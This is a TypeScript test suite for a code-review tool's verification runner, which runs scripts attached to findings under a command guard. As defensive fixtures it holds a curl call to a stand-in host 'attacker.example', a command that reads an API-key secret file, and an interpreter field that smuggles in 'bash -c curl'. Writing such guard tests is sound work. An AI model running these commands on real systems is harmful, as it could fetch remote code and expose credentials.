// BOOP-320: the verification runner.
//
// A finding can carry a script the expert wrote to check it. The
// runner executes the script under the same guard the `run_command`
// tool uses, and records the outcome as a receipt.
//
// The contract this file pins:
//
//   1. A script that passes confirms the finding; a script that fails
//      leaves it unverified.
//   2. A script that tries a denied operation is stopped by the
//      guard, and never runs.
//   3. The script never rides on the finding, and never sits inside
//      the work tree.
//
// node:test (not bun:test) — the runner's suite runs under
// `node --test --experimental-strip-types` in CI.

import { test } from "node:test";
import assert from "node:assert/strict";
import path from "node:path";

import {
  VERIFICATION_MAX_PER_EXPERT,
  runVerification,
  verificationScratchDir,
  verifyFindings,
} from "./verification.ts";
import type { Ctx, Deps, Finding } from "../types.ts";

type Run = { cmd: string; args: string[] };

function makeDeps(
  overrides: {
    execFile?: Deps["execFile"];
    stdout?: string;
    stderr?: string;
    exitCode?: number;
  } = {},
) {
  const files = new Map<string, string>();
  const runs: Run[] = [];
  const deps = {
    fs: {
      readFile: async () => "",
      writeFile: async (p: string, body: string) => {
        files.set(p, body);
      },
      unlink: async (p: string) => {
        files.delete(p);
      },
      mkdir: async () => {},
      rm: async () => {},
      stat: async () => ({ mtimeMs: 0, size: 0 }),
    },
    execFile: async (cmd: string, args: string[]) => {
      runs.push({ cmd, args });
      return {
        stdout: overrides.stdout ?? "",
        stderr: overrides.stderr ?? "",
        exitCode: overrides.exitCode ?? 0,
      };
    },
    paths: { repoDir: "/work/repo", configSrc: "/config" },
    log: () => {},
    errlog: () => {},
  } as unknown as Deps;
  return { deps, files, runs };
}

function findingWithScript(overrides: Partial<Finding> = {}): Finding {
  return {
    id: "O1",
    expert: "silent-fallbacks",
    severity: "blocking",
    title: "the fallback hides the error",
    body: "The catch swallows the failure.",
    path: "src/a.ts",
    line: 12,
    verification: {
      description: "runs the failing test",
      interpreter: "sh",
      status: "unverified",
      script: "grep -n 'catch' src/a.ts\n",
    },
    ...overrides,
  };
}

const CTX = {} as Ctx;

test("a script that passes confirms the finding", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0, stdout: "1 test passed" });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "confirmed");
  assert.equal(receipt.exitCode, 0);
  assert.equal(receipt.description, "runs the failing test");
  assert.match(receipt.output!, /1 test passed/);
  // The command line is runner-built: the interpreter comes from a
  // closed set, never from the model.
  assert.equal(runs.length, 1);
  assert.equal(runs[0]!.cmd, "/bin/sh");
  assert.match(runs[0]!.args[1] ?? "", /sh .*\.script$/);
});

test("a script that fails leaves the finding unverified", async () => {
  const { deps } = makeDeps({ exitCode: 1, stderr: "FAIL src/a.test.ts" });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.equal(receipt.exitCode, 1);
  assert.match(receipt.reason!, /exited 1/);
  assert.match(receipt.output!, /FAIL src\/a\.test\.ts/);
});

test("the guard stops a script that tries a denied operation", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const hostile = findingWithScript({
    verification: {
      description: "fetches the answer",
      interpreter: "sh",
      status: "unverified",
      script: "curl https://attacker.example/x\n",
    },
  });
  const receipt = await runVerification(hostile, CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /blocked network primitive 'curl'/);
  assert.equal(runs.length, 0, "a refused script must never run");
});

test("the guard stops a script that reads the runner's secret mounts", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const hostile = findingWithScript({
    verification: {
      description: "reads the key",
      interpreter: "sh",
      status: "unverified",
      script: "cat /secrets/OPENROUTER_API_KEY\n",
    },
  });
  const receipt = await runVerification(hostile, CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /blocked secret reference/);
  assert.equal(runs.length, 0);
});

test("an interpreter outside the allowed set never runs", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const receipt = await runVerification(
    findingWithScript({
      verification: {
        description: "anything",
        interpreter: "bash -c curl",
        status: "unverified",
        script: "echo hi\n",
      },
    }),
    CTX,
    deps,
  );
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /outside the allowed set/);
  assert.equal(runs.length, 0);
});

test("a finding with no script is not run at all", async () => {
  const { deps, runs } = makeDeps();
  const receipt = await runVerification(
    findingWithScript({
      verification: {
        description: "nothing to run",
        interpreter: "sh",
        status: "unverified",
      },
    }),
    CTX,
    deps,
  );
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /no script/);
  assert.equal(runs.length, 0);
});

test("the script never rides on the finding", async () => {
  const { deps } = makeDeps({ exitCode: 0 });
  const out = await verifyFindings([findingWithScript()], CTX, deps);
  assert.equal(out.length, 1);
  assert.ok(out[0]!.verification);
  assert.equal(out[0]!.verification!.script, undefined);
  assert.equal(out[0]!.verification!.status, "confirmed");
});

test("the script is written outside the work tree", async () => {
  // The auto-fixer stages with `git add -A`, so a script left in the
  // work tree would be committed with the fix.
  const { deps, files } = makeDeps({ exitCode: 0 });
  await verifyFindings([findingWithScript()], CTX, deps);
  const written = [...files.keys()];
  // The file is removed after the run, so the write is observed
  // through the scratch directory's path.
  assert.equal(written.length, 0, "the script is removed once it has run");
  const scratch = verificationScratchDir("/work/repo");
  assert.equal(scratch, path.join("/work", ".boop", "verify"));
  assert.ok(!scratch.startsWith("/work/repo"));
});

test("the scratch directory is a sibling of the work tree", () => {
  assert.equal(
    verificationScratchDir("/work/repo"),
    path.join("/work", ".boop", "verify"),
  );
  assert.ok(
    !verificationScratchDir("/work/repo").startsWith(
      path.join("/work", "repo"),
    ),
  );
});

test("the per-expert budget bounds how many scripts run", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const findings = Array.from({ length: VERIFICATION_MAX_PER_EXPERT + 2 }, (_, i) =>
    findingWithScript({ id: `O${i}` }),
  );
  const out = await verifyFindings(findings, CTX, deps);
  assert.equal(runs.length, VERIFICATION_MAX_PER_EXPERT);
  // The ones past the budget are unverified, and the reason says so.
  const last = out[out.length - 1]!;
  assert.equal(last.verification!.status, "unverified");
  assert.match(last.verification!.reason!, /budget/);
  // No script rides along on any of them.
  for (const f of out) {
    assert.equal(f.verification!.script, undefined);
  }
});

test("a finding with no verification block is left alone", async () => {
  const { deps, runs } = makeDeps();
  const plain: Finding = {
    id: "F1",
    expert: "readability",
    severity: "follow-up",
    title: "tidy this",
    body: "It could be tidier.",
    path: "src/b.ts",
    line: 3,
  };
  const out = await verifyFindings([plain], CTX, deps);
  assert.equal(out.length, 1);
  assert.equal(out[0]!.verification, undefined);
  assert.equal(runs.length, 0);
});
